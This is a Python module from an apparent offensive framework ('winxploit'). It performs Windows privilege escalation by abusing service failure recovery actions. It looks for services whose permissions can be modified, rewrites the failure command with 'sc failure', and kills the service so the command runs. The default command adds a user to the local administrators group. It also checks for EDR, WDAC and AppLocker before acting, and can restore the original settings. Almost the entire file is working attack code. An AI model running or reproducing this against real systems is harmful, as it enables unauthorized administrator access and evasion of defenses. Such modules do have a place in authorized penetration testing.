"""
winxploit.modules.escalation.service.failure_abuse - Service Failure Action Abuse
=================================================================================

Exploits the Windows service failure recovery mechanism.  When a service
is configured to execute a command on failure (``sc failure ... actions=
run/.../`` or ``command=``), an attacker with ``SERVICE_CHANGE_CONFIG``
rights can modify the failure action to run an arbitrary command, then
crash or stop the service to trigger recovery.

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_applocker_status,
    check_edr_presence,
    check_wdac_status,
)
from winxploit.utils.locale import parse_sc_query, sanitize_command_arg

logger = logging.getLogger(__name__)


class ServiceFailureAbuse(BaseModule):
    """Abuse Windows service failure recovery actions to execute arbitrary
    commands under the service account.

    The attack flow:
    1. Query the service failure configuration via ``sc qfailure``.
    2. Save the original failure configuration for cleanup.
    3. Modify the failure actions to execute a command:
       ``sc failure <svc> reset= 0 actions= run/0/run/0/run/0 command= "<cmd>"``
    4. Trigger a service failure by stopping the service process.
    5. The SCM automatically runs the configured failure command.
    6. Cleanup restores the original failure configuration.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/failure_abuse"
    description = (
        "Abuse Windows service failure recovery actions to execute "
        "arbitrary commands as the service account"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://docs.microsoft.com/en-us/windows/win32/services/service-failure-actions",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#services",
    ]
    mitre_attack = ["T1543.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Service failure configuration change",
        "Service stop (EventID 7036)",
        "Process creation (sc.exe)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _target_service: str = ""
    _original_failure_config: dict[str, Any] = {}

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute as the failure recovery action",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a modifiable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services whose failure config is modifiable."""
        try:
            service_name = self.get_option("SERVICE_NAME")

            if service_name:
                modifiable = await self._can_modify_failure_config(
                    session, service_name
                )
                if modifiable:
                    return CheckResult.likely_vulnerable(
                        confidence=0.9,
                        details=(
                            f"Service '{service_name}' failure configuration "
                            "is modifiable by the current user"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=(
                        f"Cannot modify failure configuration for '{service_name}'"
                    )
                )

            # Auto-discover
            vulnerable = await self._find_modifiable_services(session)
            if vulnerable:
                svc_names = vulnerable[:5]
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"Found {len(vulnerable)} service(s) with modifiable "
                        f"failure configs: {', '.join(svc_names)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No services with modifiable failure configurations found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the service failure abuse attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            service_name = self.get_option("SERVICE_NAME")
            raw_command = self.get_option("COMMAND")
            auto_select = self.get_option("AUTO_SELECT")

            # Sanitize command to prevent injection
            try:
                command = sanitize_command_arg(raw_command)
            except ValueError as ve:
                return ModuleResult.failure(
                    error=f"COMMAND option contains unsafe content: {ve}"
                )

            # -- Resolve target --------------------------------------------------
            if not service_name and auto_select:
                output_lines.append("[*] Auto-selecting modifiable service...")
                modifiable = await self._find_modifiable_services(session)
                if not modifiable:
                    return ModuleResult.failure(
                        error=(
                            "No services with modifiable failure "
                            "configurations found"
                        ),
                        output="\n".join(output_lines),
                    )
                service_name = modifiable[0]
                output_lines.append(f"[+] Selected service: {service_name}")

            if not service_name:
                return ModuleResult.failure(
                    error="No SERVICE_NAME specified and AUTO_SELECT is disabled"
                )

            self._target_service = service_name

            # -- Save original failure configuration ----------------------------
            output_lines.append(
                f"[*] Querying failure configuration for '{service_name}'..."
            )
            original_config = await self._get_failure_config(session, service_name)
            self._original_failure_config = original_config
            output_lines.append(
                f"[*] Original failure config: "
                f"reset_period={original_config.get('reset_period', 'N/A')}, "
                f"actions={original_config.get('actions', 'N/A')}, "
                f"command={original_config.get('command', 'N/A')}"
            )

            # -- Modify failure configuration -----------------------------------
            output_lines.append(
                f"[*] Setting failure action command to: {command}"
            )
            config_cmd = (
                f'sc failure "{service_name}" reset= 0 '
                f'actions= run/0/run/0/run/0 command= "{command}"'
            )
            result = await self._exec(session, config_cmd)
            if result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to modify failure configuration: "
                        f"{result[1] or result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Failure configuration modified successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=service_name,
                    action=ArtifactAction.MODIFIED,
                    cleanup_command=self._build_restore_command(
                        service_name, original_config
                    ),
                    description=(
                        f"Modified failure actions for service '{service_name}' "
                        f"to execute: {command}"
                    ),
                )
            )

            # -- Verify the configuration was applied ---------------------------
            new_config = await self._get_failure_config(session, service_name)
            output_lines.append(
                f"[*] Verified failure config: "
                f"actions={new_config.get('actions', 'N/A')}, "
                f"command={new_config.get('command', 'N/A')}"
            )

            # -- Trigger service failure ----------------------------------------
            output_lines.append(
                f"[*] Triggering failure of service '{service_name}'..."
            )

            # Method 1: Try to get the PID and kill the process
            pid = await self._get_service_pid(session, service_name)
            failure_triggered = False

            if pid:
                output_lines.append(
                    f"[*] Service PID: {pid}; attempting to kill process..."
                )
                kill_result = await self._exec(
                    session, f"taskkill /F /PID {pid}"
                )
                if kill_result[2] == 0:
                    output_lines.append(
                        "[+] Process killed; SCM should trigger failure action"
                    )
                    failure_triggered = True
                else:
                    output_lines.append(
                        f"[!] taskkill failed: {kill_result[0].strip()}"
                    )

            # Method 2: Fall back to sc stop
            if not failure_triggered:
                output_lines.append(
                    "[*] Attempting sc stop to trigger failure..."
                )
                stop_result = await self._exec(
                    session, f'sc stop "{service_name}"'
                )
                if stop_result[2] == 0:
                    output_lines.append(
                        "[+] Service stopped; failure action may trigger on "
                        "subsequent start failure"
                    )
                else:
                    output_lines.append(
                        f"[!] sc stop returned code {stop_result[2]}: "
                        f"{stop_result[0].strip()}"
                    )

            # Wait for SCM to process the failure
            await self._exec(session, "ping -n 5 127.0.0.1 >nul 2>&1")

            output_lines.append(
                "[+] Failure action should have executed the configured command"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Service failure abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "command": command,
                "original_config": self._original_failure_config,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1543.003"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original service failure configuration."""
        if not self._target_service or not self._original_failure_config:
            return False

        try:
            restore_cmd = self._build_restore_command(
                self._target_service, self._original_failure_config
            )
            result = await self._exec(session, restore_cmd)
            return result[2] == 0
        except Exception:
            return False

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC, and AppLocker before exploitation."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} — "
                    "service failure config changes and spawned processes "
                    "may trigger alerts"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            wdac_enforced = await check_wdac_status(session)
            if wdac_enforced:
                warnings.append(
                    "WDAC is enforcing — failure recovery commands may be "
                    "blocked if they launch unsigned binaries"
                )
        except Exception as exc:
            logger.debug("WDAC pre-flight check failed: %s", exc)

        try:
            applocker_enabled, applocker_rules = await check_applocker_status(
                session
            )
            if applocker_enabled:
                exe_rules = applocker_rules.get("Exe", 0)
                warnings.append(
                    f"AppLocker is enforcing ({exe_rules} Exe rules) — "
                    "failure recovery commands may be blocked by policy"
                )
        except Exception as exc:
            logger.debug("AppLocker pre-flight check failed: %s", exc)

        return warnings

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_failure_config(
        self, session: Any, service_name: str
    ) -> dict[str, Any]:
        """Parse the output of ``sc qfailure <service>`` into a dict.

        Uses locale-resilient matching: field names vary across Windows
        locales (e.g. ``RESET_PERIOD`` in English, ``ZURÜCKSETZUNGSZEITRAUM``
        in German, ``PÉRIODE_DE_RÉINITIALISATION`` in French).  We match
        by pattern keywords instead of exact strings.

        Returns a dict with keys: ``reset_period``, ``actions``, ``command``,
        ``reboot_msg``.
        """
        config: dict[str, Any] = {
            "reset_period": "",
            "actions": "",
            "command": "",
            "reboot_msg": "",
        }

        stdout, _, rc = await self._exec(
            session, f'sc qfailure "{service_name}"'
        )
        if rc != 0 or not stdout:
            return config

        # Locale-aware field keyword sets (uppercase for comparison).
        _RESET_KEYWORDS = ("RESET_PERIOD", "ZURÜCKSETZUNG", "PÉRIODE", "PERIODO")
        _REBOOT_KEYWORDS = ("REBOOT_MESSAGE", "NEUSTART", "REDÉMARRAGE", "REINICIO")
        _COMMAND_KEYWORDS = ("COMMAND_LINE", "BEFEHLSZEILE", "LIGNE_DE_COMMANDE", "LÍNEA_DE_COMANDO")
        _ACTION_KEYWORDS = ("FAILURE_ACTIONS", "FEHLERAKTIONEN", "ACTIONS_EN_CAS", "ACCIONES_DE_ERROR")

        for line in stdout.splitlines():
            line = line.strip()
            if not line or ":" not in line:
                continue

            field_upper = line.split(":", 1)[0].strip().upper()
            val = line.split(":", 1)[1].strip()

            if any(kw in field_upper for kw in _RESET_KEYWORDS):
                config["reset_period"] = val
            elif any(kw in field_upper for kw in _REBOOT_KEYWORDS):
                config["reboot_msg"] = val
            elif any(kw in field_upper for kw in _COMMAND_KEYWORDS):
                config["command"] = val
            elif any(kw in field_upper for kw in _ACTION_KEYWORDS):
                config["actions"] = val

        # Also parse individual action lines (e.g., "RESTART -- Delay = 60000 ...")
        action_lines: list[str] = []
        capture = False
        for line in stdout.splitlines():
            stripped = line.strip()
            field_upper = stripped.upper()
            if any(kw in field_upper for kw in _ACTION_KEYWORDS):
                capture = True
                continue
            if capture and stripped and "--" in stripped:
                action_lines.append(stripped)

        if action_lines:
            config["action_details"] = action_lines

        return config

    async def _can_modify_failure_config(
        self, session: Any, service_name: str
    ) -> bool:
        """Test if we can modify the failure configuration of a service.

        Performs a non-destructive test by querying the SDDL and checking
        for SERVICE_CHANGE_CONFIG or GENERIC_ALL rights.
        """
        stdout, _, rc = await self._exec(
            session, f'sc sdshow "{service_name}"'
        )
        if rc != 0 or not stdout:
            return False

        sddl = stdout.strip()
        current_sid = await self._get_current_user_sid(session)

        # Check for change config rights
        dacl_match = re.search(r"D:[^\(]*((?:\([^)]+\))+)", sddl)
        if not dacl_match:
            return False

        dacl_str = dacl_match.group(1)

        interesting_sids = {"BU", "WD", "AU", "IU", "SU", "AN"}

        ace_pattern = re.compile(r"\(([^)]+)\)")
        for ace_match in ace_pattern.finditer(dacl_str):
            ace_parts = ace_match.group(1).split(";")
            if len(ace_parts) < 6:
                continue

            ace_type = ace_parts[0].strip()
            rights = ace_parts[2].strip()
            sid = ace_parts[5].strip()

            if ace_type != "A":
                continue

            is_interesting = (
                sid in interesting_sids
                or (current_sid and sid == current_sid)
            )
            if not is_interesting:
                continue

            if any(right in rights for right in ("GA", "DC", "WD", "WO")):
                return True

        return False

    async def _get_current_user_sid(self, session: Any) -> str:
        """Retrieve the SID of the current user."""
        stdout, _, _ = await self._exec(session, "whoami /user")
        if stdout:
            match = re.search(r"(S-1-[\d-]+)", stdout)
            if match:
                return match.group(1)
        return ""

    async def _get_service_pid(self, session: Any, service_name: str) -> str:
        """Get the PID of a running service."""
        stdout, _, rc = await self._exec(
            session, f'sc queryex "{service_name}"'
        )
        if rc != 0 or not stdout:
            return ""

        for line in stdout.splitlines():
            line = line.strip()
            if line.upper().startswith("PID"):
                match = re.search(r"(\d+)", line)
                if match:
                    pid = match.group(1)
                    # PID 0 means the service is not running
                    if pid != "0":
                        return pid
        return ""

    async def _find_modifiable_services(
        self, session: Any
    ) -> list[str]:
        """Find services whose failure configuration can be modified.

        Uses :func:`parse_sc_query` for locale-aware service name extraction.

        Returns a list of service names.
        """
        modifiable: list[str] = []

        stdout, _, rc = await self._exec(
            session, "sc query type= service state= all"
        )
        if rc != 0 or not stdout:
            return modifiable

        services = parse_sc_query(stdout)
        service_names = [svc.name for svc in services if svc.name]

        for svc_name in service_names:
            if await self._can_modify_failure_config(session, svc_name):
                modifiable.append(svc_name)
                if len(modifiable) >= 10:
                    break

        return modifiable

    @staticmethod
    def _build_restore_command(
        service_name: str, original_config: dict[str, Any]
    ) -> str:
        """Build the ``sc failure`` command to restore the original config."""
        reset_period = original_config.get("reset_period", "0")
        # Extract numeric value from strings like "86400 seconds"
        reset_match = re.search(r"(\d+)", str(reset_period))
        reset_val = reset_match.group(1) if reset_match else "0"

        original_command = original_config.get("command", "")

        # Build the actions string from action_details if available
        action_details = original_config.get("action_details", [])
        if action_details:
            actions_parts: list[str] = []
            for detail in action_details:
                detail_upper = detail.upper()
                if "RESTART" in detail_upper:
                    delay_match = re.search(r"(\d+)", detail)
                    delay = delay_match.group(1) if delay_match else "60000"
                    actions_parts.append(f"restart/{delay}")
                elif "RUN PROCESS" in detail_upper:
                    delay_match = re.search(r"(\d+)", detail)
                    delay = delay_match.group(1) if delay_match else "0"
                    actions_parts.append(f"run/{delay}")
                elif "REBOOT" in detail_upper:
                    delay_match = re.search(r"(\d+)", detail)
                    delay = delay_match.group(1) if delay_match else "60000"
                    actions_parts.append(f"reboot/{delay}")
                else:
                    actions_parts.append("")
            actions_str = "/".join(actions_parts)
        else:
            # Default: no failure actions
            actions_str = "////"

        cmd = (
            f'sc failure "{service_name}" reset= {reset_val} '
            f'actions= {actions_str}'
        )
        if original_command:
            cmd += f' command= "{original_command}"'
        else:
            cmd += ' command= ""'

        return cmd
